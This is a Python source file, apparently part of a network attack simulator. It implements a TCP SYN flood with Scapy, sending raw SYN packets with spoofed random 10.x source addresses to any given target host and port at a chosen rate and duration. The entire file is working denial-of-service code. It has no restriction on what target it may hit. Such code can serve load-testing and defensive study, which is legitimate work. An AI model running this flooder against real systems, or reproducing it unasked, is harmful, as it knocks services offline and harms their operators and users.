"""
simulator/syn_flood.py
TCP SYN flood using Scapy raw packets.
Requires root/administrator privileges.
"""

import threading
import time
import random

try:
    from scapy.all import IP, TCP, send, RandShort
    SCAPY_OK = True
except ImportError:
    SCAPY_OK = False


def run(target: str, port: int, rate: int, duration: int, stop_event: threading.Event):
    """
    Sends TCP SYN packets to target:port at ~rate packets/second.
    Spoofs random source IPs to simulate a distributed flood.
    """
    if not SCAPY_OK:
        print("[SYN Flood] ⚠ Scapy not installed. Run: pip install scapy")
        return

    if duration > 0:
        threading.Timer(duration, stop_event.set).start()

    interval = 1.0 / max(rate, 1)
    sent = 0
    print(f"[SYN Flood] 🔴 Target={target}:{port} rate={rate}pps")

    while not stop_event.is_set():
        src_ip = f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
        pkt = IP(src=src_ip, dst=target) / TCP(sport=RandShort(), dport=port, flags="S")
        send(pkt, verbose=False)
        sent += 1
        if sent % 500 == 0:
            print(f"[SYN Flood] Sent {sent} SYN packets")
        time.sleep(interval)
